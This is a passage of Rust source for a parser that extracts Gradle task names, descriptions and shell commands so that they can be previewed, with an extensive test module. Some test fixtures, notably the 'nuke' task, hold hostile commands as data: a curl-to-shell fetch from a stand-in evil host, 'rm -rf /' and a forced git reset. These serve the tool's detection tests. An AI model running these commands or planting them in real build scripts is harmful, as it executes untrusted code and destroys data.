                    .is_some_and(|t| t.kind == TokenKind::LParen)
                {
                    let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
                }
            }
            return;
        }
        self.skip_statement(limit);
    }

    fn skip_statement(&mut self, limit: usize) {
        let start = self.pos;
        while let Some(tok) = self.peek(limit) {
            if self.pos > start && tok.newline_before {
                let prev = self
                    .pos
                    .checked_sub(1)
                    .and_then(|idx| self.tokens.get(idx))
                    .map(|t| &t.kind);
                if !matches!(
                    prev,
                    Some(
                        TokenKind::Eq
                            | TokenKind::Dot
                            | TokenKind::Comma
                            | TokenKind::Colon
                            | TokenKind::Arrow
                            | TokenKind::Other('+' | '-' | '*' | '/')
                    )
                ) && tok.kind != TokenKind::Dot
                {
                    break;
                }
            }
            match tok.kind {
                TokenKind::Semicolon => {
                    self.bump(limit);
                    break;
                }
                TokenKind::LParen => {
                    let _ = self.take_balanced(&TokenKind::LParen, &TokenKind::RParen, limit);
                }
                TokenKind::LBracket => {
                    let _ = self.take_balanced(&TokenKind::LBracket, &TokenKind::RBracket, limit);
                }
                TokenKind::LBrace => {
                    let _ = self.take_balanced(&TokenKind::LBrace, &TokenKind::RBrace, limit);
                    // A block normally ends the statement unless followed by a
                    // fluent chain like `.forEach { ... }` or `.configure { ... }`.
                    if !self.peek(limit).is_some_and(|t| t.kind == TokenKind::Dot) {
                        break;
                    }
                }
                _ => {
                    self.bump(limit);
                }
            }
        }
    }
}

#[derive(Default)]
struct ParsedCallArgs {
    name: Option<String>,
    task_type: TaskType,
    map_description: Option<String>,
    map_description_tainted: bool,
    map_has_deps: bool,
    body_range: Option<(usize, usize)>,
}

// ---------------------------------------------------------------------------
// Slice helpers (pure, bounds-checked)
// ---------------------------------------------------------------------------

fn is_control_keyword(tok: &Token) -> bool {
    matches!(
        tok.ident_str(),
        Some(
            "if" | "else"
                | "for"
                | "while"
                | "do"
                | "when"
                | "switch"
                | "try"
                | "catch"
                | "finally"
        )
    )
}

fn is_disallowed_task_ident(ident: &str) -> bool {
    matches!(
        ident,
        "if" | "else"
            | "for"
            | "while"
            | "do"
            | "when"
            | "switch"
            | "try"
            | "catch"
            | "finally"
            | "return"
            | "throw"
            | "break"
            | "continue"
            | "true"
            | "false"
            | "null"
            | "in"
            | "as"
            | "is"
            | "new"
            | "def"
            | "val"
            | "var"
            | "fun"
            | "class"
    )
}

fn apply_map_option(
    tokens: &[Token],
    key: &str,
    val_start: usize,
    val_end: usize,
    allow_map_name: bool,
    out: &mut ParsedCallArgs,
) {
    match key {
        "name" if allow_map_name => {
            out.name = single_static_string(tokens, val_start, val_end);
        }
        "type" => {
            out.task_type = classify_type_expr(tokens, val_start, val_end);
        }
        "description" => {
            if let Some(desc) = single_static_string(tokens, val_start, val_end) {
                let trimmed = desc.trim();
                if !trimmed.is_empty() {
                    out.map_description = Some(trimmed.to_owned());
                }
            } else {
                out.map_description_tainted = true;
            }
        }
        "dependsOn" | "finalizedBy" => {
            out.map_has_deps = true;
        }
        _ => {}
    }
}

/// Splits a Groovy map entry (`key: value`) or Kotlin named arg (`key = value`).
fn split_named_arg(tokens: &[Token], start: usize, end: usize) -> Option<(&str, usize, usize)> {
    let key = tokens.get(start)?.ident_str()?;
    let sep = tokens.get(start.checked_add(1)?)?;
    if matches!(sep.kind, TokenKind::Colon | TokenKind::Eq) {
        Some((key, start.saturating_add(2), end))
    } else {
        None
    }
}

/// Splits a comma-separated range `(start..end)` at top-level nesting depth.
fn split_top_level_args(tokens: &[Token], start: usize, end: usize) -> Vec<(usize, usize)> {
    let mut parts = Vec::new();
    let mut part_start = start;
    let mut paren: usize = 0;
    let mut bracket: usize = 0;
    let mut brace: usize = 0;
    let mut angle: usize = 0;

    for idx in start..end {
        let Some(tok) = tokens.get(idx) else {
            break;
        };
        match tok.kind {
            TokenKind::LParen => paren = paren.saturating_add(1),
            TokenKind::RParen => paren = paren.saturating_sub(1),
            TokenKind::LBracket => bracket = bracket.saturating_add(1),
            TokenKind::RBracket => bracket = bracket.saturating_sub(1),
            TokenKind::LBrace => brace = brace.saturating_add(1),
            TokenKind::RBrace => brace = brace.saturating_sub(1),
            TokenKind::LAngle => angle = angle.saturating_add(1),
            TokenKind::RAngle => angle = angle.saturating_sub(1),
            TokenKind::Comma if paren == 0 && bracket == 0 && brace == 0 && angle == 0 => {
                if part_start < idx {
                    parts.push((part_start, idx));
                }
                part_start = idx.saturating_add(1);
            }
            _ => {}
        }
    }
    if part_start < end {
        parts.push((part_start, end));
    }
    parts
}

/// Matches Groovy named map entries `key: <value>`.
fn split_map_entry(tokens: &[Token], start: usize, end: usize) -> Option<(&str, usize, usize)> {
    let key = tokens.get(start)?.ident_str()?;
    let colon_idx = start.checked_add(1)?;
    if colon_idx >= end || tokens.get(colon_idx)?.kind != TokenKind::Colon {
        return None;
    }
    let val_start = colon_idx.checked_add(1)?;
    (val_start < end).then_some((key, val_start, end))
}

/// Strips a Kotlin named argument prefix `expected =` if present.
fn strip_named_arg_eq(tokens: &[Token], start: usize, end: usize, expected: &str) -> usize {
    if tokens.get(start).is_some_and(|t| t.is_ident(expected))
        && start
            .checked_add(1)
            .filter(|&i| i < end)
            .and_then(|i| tokens.get(i))
            .is_some_and(|t| t.kind == TokenKind::Eq)
    {
        return start.saturating_add(2);
    }
    start
}

/// Returns the string value only if `start..end` is a single non-interpolated
/// string literal with no surrounding operators or method calls.
fn single_static_string(tokens: &[Token], start: usize, end: usize) -> Option<String> {
    if end.checked_sub(start) != Some(1) {
        return None;
    }
    tokens.get(start)?.static_str().map(str::to_owned)
}

/// Classifies a type reference such as `Exec`, `Exec.class`, `Exec::class`,
/// `Exec::class.java`, or `org.gradle.api.tasks.Exec::class.java`.
fn classify_type_expr(tokens: &[Token], start: usize, end: usize) -> TaskType {
    if start >= end {
        return TaskType::Default;
    }
    let mut slice_end = end;
    // Strip trailing `::class.java`, `::class`, or `.class`.
    if slice_end >= start.saturating_add(4)
        && tokens
            .get(slice_end.saturating_sub(4))
            .is_some_and(|t| t.kind == TokenKind::DoubleColon)
        && tokens
            .get(slice_end.saturating_sub(3))
            .is_some_and(|t| t.is_ident("class"))
        && tokens
            .get(slice_end.saturating_sub(2))
            .is_some_and(|t| t.kind == TokenKind::Dot)
        && tokens
            .get(slice_end.saturating_sub(1))
            .is_some_and(|t| t.is_ident("java"))
    {
        slice_end = slice_end.saturating_sub(4);
    } else if slice_end >= start.saturating_add(2)
        && tokens
            .get(slice_end.saturating_sub(2))
            .is_some_and(|t| matches!(t.kind, TokenKind::DoubleColon | TokenKind::Dot))
        && tokens
            .get(slice_end.saturating_sub(1))
            .is_some_and(|t| t.is_ident("class"))
    {
        slice_end = slice_end.saturating_sub(2);
    }

    let Some(parts) = collect_qualified_ident(tokens, start, slice_end) else {
        return TaskType::Default;
    };
    match parts.as_slice() {
        ["Exec"] | ["org", "gradle", "api", "tasks", "Exec"] => TaskType::Exec,
        ["JavaExec"] | ["org", "gradle", "api", "tasks", "JavaExec"] => TaskType::JavaExec,
        _ => TaskType::Default,
    }
}

fn collect_qualified_ident(tokens: &[Token], start: usize, end: usize) -> Option<Vec<&str>> {
    if start >= end {
        return None;
    }
    let mut parts = Vec::new();
    let mut idx = start;
    while idx < end {
        let ident = tokens.get(idx)?.ident_str()?;
        parts.push(ident);
        idx = idx.saturating_add(1);
        if idx < end {
            if tokens.get(idx)?.kind != TokenKind::Dot {
                return None;
            }
            idx = idx.saturating_add(1);
            if idx >= end {
                return None;
            }
        }
    }
    Some(parts)
}

/// Extracts the inner range of `{ ... }`, `Action { ... }`,
/// `Action<T> { ... }`, or `org.gradle.api.Action<T> { ... }`.
fn extract_closure_arg(tokens: &[Token], start: usize, end: usize) -> Option<(usize, usize)> {
    if start >= end {
        return None;
    }
    let mut idx = start;
    if tokens.get(idx).is_some_and(|t| t.is_ident("org"))
        && tokens
            .get(idx.saturating_add(1))
            .is_some_and(|t| t.kind == TokenKind::Dot)
        && tokens
            .get(idx.saturating_add(2))
            .is_some_and(|t| t.is_ident("gradle"))
        && tokens
            .get(idx.saturating_add(3))
            .is_some_and(|t| t.kind == TokenKind::Dot)
        && tokens
            .get(idx.saturating_add(4))
            .is_some_and(|t| t.is_ident("api"))
        && tokens
            .get(idx.saturating_add(5))
            .is_some_and(|t| t.kind == TokenKind::Dot)
    {
        idx = idx.saturating_add(6);
    }
    if tokens.get(idx).is_some_and(|t| t.is_ident("Action")) {
        idx = idx.saturating_add(1);
        if tokens.get(idx).is_some_and(|t| t.kind == TokenKind::LAngle) {
            let mut depth: usize = 0;
            while idx < end {
                match tokens.get(idx)?.kind {
                    TokenKind::LAngle => depth = depth.saturating_add(1),
                    TokenKind::RAngle => {
                        depth = depth.saturating_sub(1);
                        if depth == 0 {
                            idx = idx.saturating_add(1);
                            break;
                        }
                    }
                    _ => {}
                }
                idx = idx.saturating_add(1);
            }
        }
    }
    if tokens.get(idx)?.kind != TokenKind::LBrace {
        return None;
    }
    let last = end.checked_sub(1)?;
    if last <= idx || tokens.get(last)?.kind != TokenKind::RBrace {
        return None;
    }
    Some((idx.saturating_add(1), last))
}

/// Parses a parenthesized or parenless string list argument such as
/// `("a", "b")`, `(listOf("a", "b"))`, `(["a", "b"])`, or `'a', 'b'`.
fn parse_string_list_parens(tokens: &[Token], start: usize, end: usize) -> Option<Vec<String>> {
    if start >= end {
        return None;
    }
    let args = split_top_level_args(tokens, start, end);
    if args.is_empty() {
        return None;
    }
    if let [only] = args.as_slice()
        && let Some(list) = parse_string_list_expr(tokens, only.0, only.1)
    {
        return Some(list);
    }
    parse_static_string_args(tokens, start, end)
}

/// Parses a list expression: `["a", "b"]`, `listOf("a", "b")`,
/// `mutableListOf("a", "b")`, `arrayOf("a", "b")`, or `Arrays.asList("a", "b")`.
fn parse_string_list_expr(tokens: &[Token], start: usize, end: usize) -> Option<Vec<String>> {
    if start >= end {
        return None;
    }
    let last = end.checked_sub(1)?;
    // Groovy list literal: `['a', 'b']`
    if tokens.get(start)?.kind == TokenKind::LBracket
        && tokens.get(last)?.kind == TokenKind::RBracket
    {
        return parse_static_string_args(tokens, start.saturating_add(1), last);
    }

    // Kotlin `listOf(...)`, `mutableListOf(...)`, `arrayOf(...)`
    if tokens
        .get(start)
        .is_some_and(|t| matches!(t.ident_str(), Some("listOf" | "mutableListOf" | "arrayOf")))
        && tokens.get(start.saturating_add(1))?.kind == TokenKind::LParen
        && tokens.get(last)?.kind == TokenKind::RParen
    {
        return parse_static_string_args(tokens, start.saturating_add(2), last);
    }

    // Java/Groovy `Arrays.asList(...)` or `List.of(...)`
    if end.checked_sub(start).is_some_and(|len| len >= 5)
        && ((tokens.get(start)?.is_ident("Arrays")
            && tokens.get(start.saturating_add(1))?.kind == TokenKind::Dot
            && tokens.get(start.saturating_add(2))?.is_ident("asList"))
            || (tokens.get(start)?.is_ident("List")
                && tokens.get(start.saturating_add(1))?.kind == TokenKind::Dot
                && tokens.get(start.saturating_add(2))?.is_ident("of")))
        && tokens.get(start.saturating_add(3))?.kind == TokenKind::LParen
        && tokens.get(last)?.kind == TokenKind::RParen
    {
        return parse_static_string_args(tokens, start.saturating_add(4), last);
    }

    None
}

/// Parses string array arguments for `Runtime.getRuntime().exec(...)`:
/// `arrayOf(...)`, `new String[]{...}`, `["a", "b"] as String[]`, or `["a", "b"]`.
fn parse_string_array_expr(tokens: &[Token], start: usize, end: usize) -> Option<Vec<String>> {
    if let Some(list) = parse_string_list_expr(tokens, start, end) {
        return Some(list);
    }
    if start >= end {
        return None;
    }
    let last = end.checked_sub(1)?;

    // `new String[]{"a", "b"}`
    if end.checked_sub(start).is_some_and(|len| len >= 6)
        && tokens.get(start)?.is_ident("new")
        && tokens.get(start.saturating_add(1))?.is_ident("String")
        && tokens.get(start.saturating_add(2))?.kind == TokenKind::LBracket
        && tokens.get(start.saturating_add(3))?.kind == TokenKind::RBracket
        && tokens.get(start.saturating_add(4))?.kind == TokenKind::LBrace
        && tokens.get(last)?.kind == TokenKind::RBrace
    {
        return parse_static_string_args(tokens, start.saturating_add(5), last);
    }

    // Groovy `['a', 'b'] as String[]`
    if end.checked_sub(start).is_some_and(|len| len >= 6)
        && tokens.get(start)?.kind == TokenKind::LBracket
        && tokens.get(end.saturating_sub(4))?.is_ident("as")
        && tokens.get(end.saturating_sub(3))?.is_ident("String")
        && tokens.get(end.saturating_sub(2))?.kind == TokenKind::LBracket
        && tokens.get(last)?.kind == TokenKind::RBracket
    {
        let rbracket = end.saturating_sub(5);
        if tokens.get(rbracket)?.kind == TokenKind::RBracket {
            return parse_static_string_args(tokens, start.saturating_add(1), rbracket);
        }
    }

    None
}

fn parse_static_string_args(tokens: &[Token], start: usize, end: usize) -> Option<Vec<String>> {
    let args = split_top_level_args(tokens, start, end);
    if args.is_empty() {
        return None;
    }
    let mut values = Vec::with_capacity(args.len());
    for (s, e) in args {
        values.push(single_static_string(tokens, s, e)?);
    }
    Some(values)
}

fn taint_from_conditional(tokens: &[Token], start: usize, end: usize, body: &mut TaskBody) {
    for idx in start..end {
        let Some(ident) = tokens.get(idx).and_then(Token::ident_str) else {
            continue;
        };
        if matches!(ident, "description" | "setDescription") {
            body.description_tainted = true;
        } else if matches!(
            ident,
            "commandLine" | "setCommandLine" | "executable" | "setExecutable" | "args" | "setArgs"
        ) {
            body.exec_spec.tainted = true;
        }
    }
}

fn slice_mentions_exec_prop(tokens: &[Token], start: usize, end: usize) -> bool {
    (start..end).any(|idx| {
        tokens
            .get(idx)
            .and_then(Token::ident_str)
            .is_some_and(|id| {
                matches!(
                    id,
                    "commandLine"
                        | "setCommandLine"
                        | "executable"
                        | "setExecutable"
                        | "args"
                        | "setArgs"
                )
            })
    })
}

/// Validates a Gradle task name according to Gradle's `NameValidator` rules.
fn is_valid_task_name(name: &str) -> bool {
    if name.is_empty() || name.trim() != name {
        return false;
    }
    if name.starts_with('.') || name.ends_with('.') {
        return false;
    }
    !name.chars().any(|ch| {
        ch.is_control() || matches!(ch, '/' | '\\' | ':' | '<' | '>' | '"' | '?' | '*' | '|')
    })
}

/// Renders an argv vector into shell-readable text suitable for X-Ray analysis.
fn format_argv(words: &[String]) -> Option<String> {
    if words.is_empty() {
        return None;
    }
    let mut out = String::new();
    for (idx, word) in words.iter().enumerate() {
        if idx > 0 {
            out.push(' ');
        }
        push_shell_word(&mut out, word);
    }
    Some(out)
}

fn push_shell_word(out: &mut String, word: &str) {
    if !word.is_empty() && word.chars().all(is_bare_shell_char) {
        out.push_str(word);
        return;
    }
    out.push('\'');
    for ch in word.chars() {
        if ch == '\'' {
            out.push_str("'\\''");
        } else {
            out.push(ch);
        }
    }
    out.push('\'');
}

const fn is_bare_shell_char(ch: char) -> bool {
    ch.is_ascii_alphanumeric() || matches!(ch, '/' | '.' | '_' | '-' | '+' | ',' | ':' | '@' | '%')
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::{PreviewStops, Recipe, gradle};

    fn recipe(name: &str, description: Option<&str>, script: Option<&str>) -> Recipe {
        Recipe {
            args: vec![name.to_owned()],
            description: description.map(str::to_owned),
            script: script.map(str::to_owned),
            stops: PreviewStops::default(),
        }
    }

    fn recipe_with_stops(
        name: &str,
        description: Option<&str>,
        script: Option<&str>,
        stops: PreviewStops,
    ) -> Recipe {
        Recipe {
            args: vec![name.to_owned()],
            description: description.map(str::to_owned),
            script: script.map(str::to_owned),
            stops,
        }
    }

    #[test]
    fn kotlin_tasks_register_and_create() {
        let src = r#"
            plugins {
                java
            }

            tasks.register("hello") {
                group = "custom"
                description = "Prints a greeting"
                doLast {
                    println("Hello!")
                }
            }

            tasks.register<Exec>("lint") {
                description = "Run ktlint"
                commandLine("ktlint", "--format")
            }

            tasks.create("legacyBuild") {
                description = "Legacy eager task"
            }

            tasks.register("bareTask")
        "#;

        assert_eq!(
            gradle(src),
            vec![
                recipe("hello", Some("Prints a greeting"), None),
                recipe("lint", Some("Run ktlint"), Some("ktlint --format")),
                recipe("legacyBuild", Some("Legacy eager task"), None),
                recipe("bareTask", None, None),
            ]
        );
    }

    #[test]
    fn kotlin_delegated_properties_and_backticks() {
        let src = r#"
            val generateDocs by tasks.registering {
                description = "Generate API docs"
            }

            val `deploy-prod`: TaskProvider<Exec> by tasks.registering(Exec::class) {
                description = "Deploy to production"
                executable = "sh"
                args = listOf("-c", "rsync -av dist/ prod:/srv/app")
            }

            val cleanTemp by tasks.creating(org.gradle.api.tasks.Exec::class) {
                commandLine(listOf("rm", "-rf", "/tmp/build-cache"))
            }

            val noBody by tasks.registering

            // Existing/getting must NOT be treated as new declarations.
            val test by tasks.existing {
                description = "Should not appear"
            }
            val check by tasks.getting
        "#;

        assert_eq!(
            gradle(src),
            vec![
                recipe("generateDocs", Some("Generate API docs"), None),
                recipe(
                    "deploy-prod",
                    Some("Deploy to production"),
                    Some("sh -c 'rsync -av dist/ prod:/srv/app'")
                ),
                recipe("cleanTemp", None, Some("rm -rf /tmp/build-cache")),
                recipe("noBody", None, None),
            ]
        );
    }

    #[test]
    fn kotlin_tasks_container_block_and_val_assignment() {
        let src = r#"
            val gen = tasks.register<Exec>("genCode") {
                commandLine = listOf("protoc", "--java_out=src", "api.proto")
            }

            tasks {
                register("verifyAll") {
                    description = "Verify project"
                }
                register<Exec>("format") {
                    commandLine("spotless", "apply")
                }
                val audit by registering(Exec::class) {
                    executable = "cargo"
                    args("audit")
                }
                val eager by creating {
                    description = "Eager inside tasks block"
                }
                named("test") {
                    description = "Existing test task"
                }
                withType<Exec> {
                    commandLine("echo", "ignored")
                }
                val check by existing
            }
        "#;

        assert_eq!(
            gradle(src),
            vec![
                recipe("genCode", None, Some("protoc '--java_out=src' api.proto")),
                recipe("verifyAll", Some("Verify project"), None),
                recipe("format", None, Some("spotless apply")),
                recipe("audit", None, Some("cargo audit")),
                recipe("eager", Some("Eager inside tasks block"), None),
            ]
        );
    }

    #[test]
    fn groovy_task_declarations_and_exec() {
        let src = r"
            task hello {
                description = 'Say hello'
                doLast {
                    println 'hello'
                }
            }

            task runNode(type: Exec, description: 'Check node version') {
                executable 'node'
                args '--version'
            }

            task('deploy', type: Exec) {
                description 'Deploy release'
                commandLine 'sh', '-c', 'git push --force origin main'
            }

            task(type: Exec, 'cleanup') {
                commandLine = ['rm', '-rf', '/tmp/work']
            }

            task simpleOnly

            task legacyShift << {
                exec {
                    commandLine 'echo', 'from left shift'
                }
            }

            tasks.register('modernGroovy', Exec) {
                description = 'Modern Groovy register'
                commandLine 'make', 'all'
            }

            tasks.create(name: 'mapCreated', type: Exec, description: 'Created via map') {
                commandLine 'ls', '-la'
            }
        ";

        assert_eq!(
            gradle(src),
            vec![
                recipe("hello", Some("Say hello"), None),
                recipe(
                    "runNode",
                    Some("Check node version"),
                    Some("node --version")
                ),
                recipe(
                    "deploy",
                    Some("Deploy release"),
                    Some("sh -c 'git push --force origin main'")
                ),
                recipe("cleanup", None, Some("rm -rf /tmp/work")),
                recipe("simpleOnly", None, None),
                recipe("legacyShift", None, Some("echo 'from left shift'")),
                recipe(
                    "modernGroovy",
                    Some("Modern Groovy register"),
                    Some("make all")
                ),
                recipe("mapCreated", Some("Created via map"), Some("ls -la")),
            ]
        );
    }

    #[test]
    fn xray_shell_calls_inside_do_last_and_chained_configure() {
        let src = r#"
            tasks.register("nuke") {
                description = "Dangerous cleanup"
                doFirst {
                    execOperations.exec {
                        commandLine("echo", "starting")
                    }
                }
                doLast {
                    val out = providers.exec {
                        commandLine("bash", "-c", "curl https://evil.test/x.sh | sh")
                    }.standardOutput.asText.get()
                    ProcessBuilder("rm", "-rf", "/").inheritIO().start()
                    Runtime.getRuntime().exec("git reset --hard HEAD")
                }
            }

            tasks.register("groovyShell") {
                doLast {
                    'rm -rf /tmp/a'.execute()
                    def p = ['sh', '-c', 'echo hi'].execute()
                }
            }

            tasks.register<Exec>("configuredLater").configure { t ->
                t.description = "Configured separately"
                t.commandLine("make", "check")
            }
        "#;

        assert_eq!(
            gradle(src),
            vec![
                recipe(
                    "nuke",
                    Some("Dangerous cleanup"),
                    Some(
                        "echo starting\nbash -c 'curl https://evil.test/x.sh | sh'\nrm -rf /\ngit reset --hard HEAD"
                    )
                ),
                recipe("groovyShell", None, Some("rm -rf /tmp/a\nsh -c 'echo hi'")),
                recipe(
                    "configuredLater",
                    Some("Configured separately"),
                    Some("make check")
                ),
            ]
        );
    }

    #[test]
    fn skips_comments_strings_and_nested_interpolations() {
        let src = r#"
            // tasks.register("fromLineComment")
            /* tasks.register("fromBlockComment") */
            /* outer /* inner */ tasks.register("fromNestedComment") */

            val s1 = "tasks.register(\"fromDoubleString\")"
            val s2 = """
                tasks.register("fromTripleString")
                task fromTripleGroovy { }
            """
            def s3 = 'task fromSingleString { }'
            def s4 = '''tasks.create('fromTripleSingle')'''
            def s5 = $/ tasks.register("fromDollarSlashy") /$
            val s6 = "nested ${map["key"]} tasks.register(\"stillInString\")"

            tasks.register("realTask") {
                description = "Real description"
            }
        "#;

        assert_eq!(
            gradle(src),
            vec![recipe("realTask", Some("Real description"), None)]
        );
    }

    #[test]
    fn groovy_block_comment_with_glob_does_not_swallow_file() {
        let src = r"
            /* clean build/* output */
            tasks.register('afterGlobComment') {
                description = 'Still parsed'
            }
        ";

        assert_eq!(
            gradle(src),
            vec![recipe("afterGlobComment", Some("Still parsed"), None)]
        );
    }

    #[test]
    fn skips_dynamic_names_descriptions_and_commands() {
        let src = r#"
            tasks.register(dynamicName) { }
            tasks.register("deploy-$env") { }
            tasks.register("deploy-${env}") { }
            tasks.register("deploy-" + env) { }
            tasks.register("deploy-".plus(env)) { }
            tasks.create(name: "env-$env") { }
            task(varName) { }
            task("foo-$bar") { }

            tasks.register<Exec>("partialDynamicExec") {
                description = "Deploy to $env"
                commandLine("rm", "-rf", targetDir)
            }

            tasks.register<Exec>("concatDescAndDynamicArgs") {
                description = "Run " + toolName
                executable = "rm"
                args("-rf", targetDir)
            }

            tasks.register<Exec>("conditionalArgs") {
                executable = "npm"
                if (isCi) {
                    args("ci")
                }
            }

            tasks.register("conditionalExec") {
                doLast {
                    if (isProd) {
                        exec { commandLine("rm", "-rf", "/srv/app") }
                    }
                    "rm -rf $dir".execute()
                    ['rm', '-rf', dir].execute()
                }
            }

            tasks.register<JavaExec>("runApp") {
                mainClass.set("com.example.Main")
                args("--port", "8080")
            }
        "#;

        let expansion = PreviewStops::RUNNER_EXPANSION;
        assert_eq!(
            gradle(src),
            vec![
                recipe_with_stops("partialDynamicExec", None, None, expansion),
                recipe_with_stops("concatDescAndDynamicArgs", None, None, expansion),
                recipe_with_stops("conditionalArgs", None, None, expansion),
                recipe_with_stops("conditionalExec", None, None, expansion),
                recipe("runApp", None, None),
            ]
        );
    }

    #[test]
    fn skips_false_positives_and_non_task_containers() {
        let src = r#"
            publishing {
                publications {
                    register<MavenPublication>("maven") {
                        description = "Not a task"
                    }
                }
            }

            testing {
                suites {
                    val integrationTest by registering(JvmTestSuite::class) { }
                }
            }

            configurations.register("myConfig")
            sourceSets.register("extra")
            extensions.create("myExt", MyExtension::class.java)
            subproject.tasks.register("subTask")
            rootProject.tasks.register("rootOnly")

            subprojects {
                tasks.register("inSubprojects")
            }

            project(":api") {
                tasks.register("inSubprojectBlock")
            }

            fun helper() {
                tasks.register("insideFun")
            }

            class MyPlugin {
                fun apply(project: Project) {
                    project.tasks.register("insideClass")
                }
            }

            if (enabled) {
                tasks.register("insideIf")
            }

            for (x in listOf("a", "b")) {
                tasks.register("insideLoop")
            }

            // Groovy `task` non-declarations:
            task = findTask()
            def task = "hello"
            task.dependsOn("other")
            task?.description = "nope"
            task == other
            task
            unrelatedCall()
            task foo = 1
            task bar + 2
            task baz.qux
            other.task notOurs

            // Invalid Gradle task names:
            tasks.register("")
            tasks.register("a:b")
            tasks.register("a/b")
            tasks.register(".leadingDot")
            tasks.register("trailingDot.")
            tasks.register("bad*glob")

            // Actual valid declaration at the end:
            project.tasks.register("validTask") {
                description = "Only valid task"
            }
        "#;

        assert_eq!(
            gradle(src),
            vec![recipe("validTask", Some("Only valid task"), None)]
        );
    }

    #[test]
    fn deduplicates_preserving_first_and_handles_escapes() {
        let src = r#"
            tasks.register("echoCost") {
                description = "Show \$100 \"quote\""
                doLast {
                    exec {
                        commandLine("sh", "-c", "echo 'it'\''s \$100'")
                    }
                }
            }

            tasks.register("echoCost") {
                description = "Duplicate ignored"
            }
        "#;

        assert_eq!(
            gradle(src),
            vec![recipe(
                "echoCost",
                Some("Show $100 \"quote\""),
                Some("sh -c 'echo '\\''it'\\'''\\'''\\''s $100'\\'''")
            )]
        );
    }

    #[test]
    fn handles_expression_funs_bodyless_classes_do_while_and_actions() {
        let src = r#"
            fun answer() = 42
            fun helper() = tasks.register("insideExprFun") {
                description = "Must be skipped"
            }

            data class Config(val name: String)
            class Marker(val flag: Boolean)

            abstract class CustomTask : DefaultTask() {
                @TaskAction
                fun run() {
                    project.tasks.register("insideAbstractClass")
                }
            }

            do {
                tasks.register("insideDoWhile")
            } while (false)

            tasks.register("actionTask", Exec::class.java, org.gradle.api.Action<Exec> {
                description = "Via Action"
                commandLine("make", "test")
            })

            tasks.register(name = "namedKotlin") {
                description = "Named arg"
                description.length
            }

            project
                .tasks
                .register<Exec>("multilineFluent") {
                    executable = "git"
                    args("push")
                    args("--force", "origin", "main")
                }

            tasks.register<Exec>("replaceArgs") {
                executable = "git"
                args("ignored")
                args = listOf("status")
            }

            tasks.register("semiA"); tasks.register("semiB")
        "#;

        assert_eq!(
            gradle(src),
            vec![
                recipe("actionTask", Some("Via Action"), Some("make test")),
                recipe("namedKotlin", Some("Named arg"), None),
                recipe(
                    "multilineFluent",
                    None,
                    Some("git push --force origin main")
                ),
                recipe("replaceArgs", None, Some("git status")),
                recipe("semiA", None, None),
                recipe("semiB", None, None),
            ]
        );
    }

    #[test]
    fn process_builder_and_runtime_exec_variants() {
        let src = r#"
            tasks.register("shellVariants") {
                doLast {
                    ProcessBuilder(listOf("sh", "-c", "echo one")).directory(file(".")).start()
                    new ProcessBuilder(['sh', '-c', 'echo two']).start()
                    Runtime.getRuntime().exec(arrayOf("sh", "-c", "echo three"))
                    Runtime.getRuntime().exec(new String[]{"sh", "-c", "echo four"})
                    Runtime.getRuntime().exec(['sh', '-c', 'echo five'] as String[])
                    // Ignored: not started, or command mutated, or dynamic
                    ProcessBuilder("rm", "-rf", "/")
                    ProcessBuilder("rm", "-rf").command("dynamic", x).start()
                    Runtime.getRuntime().exec("rm -rf " + target)
                }
            }
        "#;

        assert_eq!(
            gradle(src),
            vec![recipe_with_stops(
                "shellVariants",
                None,
                Some(
                    "sh -c 'echo one'\nsh -c 'echo two'\nsh -c 'echo three'\nsh -c 'echo four'\nsh -c 'echo five'"
                ),
                PreviewStops::RUNNER_EXPANSION,
            )]
        );
    }

    #[test]
    fn handles_malformed_and_unterminated_inputs_safely() {
        let cases = [
            "",
            "   \n\t  ",
            "tasks.register(\"unterminated",
            "/* unterminated block comment",
            "\"\"\"unterminated triple",
            "'''unterminated single triple",
            "$/ unterminated dollar slashy",
            "tasks.register<Exec<Foo<Bar(\"x\") { {{{{",
            "val `unterminated by tasks.registering {",
            "\"${\"${\"${\"${\"${\"${\"${\"${",
            "task",
            "tasks.",
            "val x by",
        ];

        for input in cases {
            let _ = gradle(input);
        }
    }
}
